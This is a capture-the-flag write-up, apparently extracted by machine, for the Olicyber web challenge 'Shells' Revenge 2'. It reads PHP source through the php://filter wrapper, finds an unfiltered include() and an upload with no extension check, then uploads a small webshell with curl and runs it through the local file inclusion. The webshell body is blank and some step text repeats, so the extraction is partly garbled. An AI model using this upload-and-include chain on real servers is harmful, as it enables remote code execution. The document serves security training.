# Shells' Revenge 2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-04D904327783A11C`
> Repository: AnouarVision/ctf-writeups
> Original path: Olicyber/OIC/Web Security/27 - ShellsRevenge2/writeup-en.md
> Source: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/27%20-%20ShellsRevenge2/writeup-en.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `lfi`
**Platform:** Unknown
**Difficulty:** 

## Description

Second version of Shells' Revenge The flag is obtained by executing the command /getflag. The site introduces a page parameter used to include pages dynamically.

## Concept

index.php: No filtering — full LFI on any file in the filesystem. upload.php (relevant parts): No extension filtering 100 byte upload size limit Upload directory: uploads/md5(REMOTE_ADDR)/

## Objective

Reproduce the documented solution for Shells' Revenge 2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 1. Initial reconnaissance
- 2. Source analysis
- 2. Source analysis (command 2)
- 4. Exploit

## Tools

curl, file

## Phases

### recon: 1. Initial reconnaissance

The main page contains a form with action="index.php?page=upload.php". The page parameter is suspicious and may be a Local File Inclusion (LFI). Read sources via the PHP filter wrapper:

```bash
curl -s "http://shellrevenge2.challs.olicyber.it/index.php?page=php://filter/convert.base64-encode/resource=index.php"
curl -s "http://shellrevenge2.challs.olicyber.it/index.php?page=php://filter/convert.base64-encode/resource=upload.php"
```

### exploitation: 2. Source analysis

index.php: No filtering — full LFI on any file in the filesystem. upload.php (relevant parts): No extension filtering 100 byte upload size limit Upload directory: uploads/md5(REMOTE_ADDR)/

```php
include($_GET["page"]);
```

### exploitation: 2. Source analysis (command 2)

index.php: No filtering — full LFI on any file in the filesystem. upload.php (relevant parts): No extension filtering 100 byte upload size limit Upload directory: uploads/md5(REMOTE_ADDR)/

```php
$name = basename($_FILES['file']['name']);
$name = htmlspecialchars($name);

if ($_FILES['file']['size'] > 100) {
    $err = 'size';
} else {
    move_uploaded_file($_FILES['file']['tmp_name'], $des);
}
```

### exploitation: 4. Exploit

Create a small webshell (28 bytes): Upload it: Response: Upload completed! /uploads/f6043818345fdff6227e343cb137620e/shell.php Execute via LFI:

```bash
echo '' > shell.php
```

### exploitation: 4. Exploit (command 2)

Create a small webshell (28 bytes): Upload it: Response: Upload completed! /uploads/f6043818345fdff6227e343cb137620e/shell.php Execute via LFI:

```bash
curl -s -X POST "http://shellrevenge2.challs.olicyber.it/index.php?page=upload.php" \
  -F "file=@shell.php" \
  -F "submit=Invia"
```

### exploitation: 4. Exploit (command 3)

Create a small webshell (28 bytes): Upload it: Response: Upload completed! /uploads/f6043818345fdff6227e343cb137620e/shell.php Execute via LFI:

```bash
curl -s "http://shellrevenge2.challs.olicyber.it/index.php?page=uploads/f6043818345fdff6227e343cb137620e/shell.php"
```

## Source

- Repository: `AnouarVision/ctf-writeups`
- Path: `Olicyber/OIC/Web Security/27 - ShellsRevenge2/writeup-en.md`
- Commit: `dff6609cbff33e8f116a5157790641860c4357a0`
- URL: https://github.com/AnouarVision/ctf-writeups/blob/dff6609cbff33e8f116a5157790641860c4357a0/Olicyber/OIC/Web%20Security/27%20-%20ShellsRevenge2/writeup-en.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
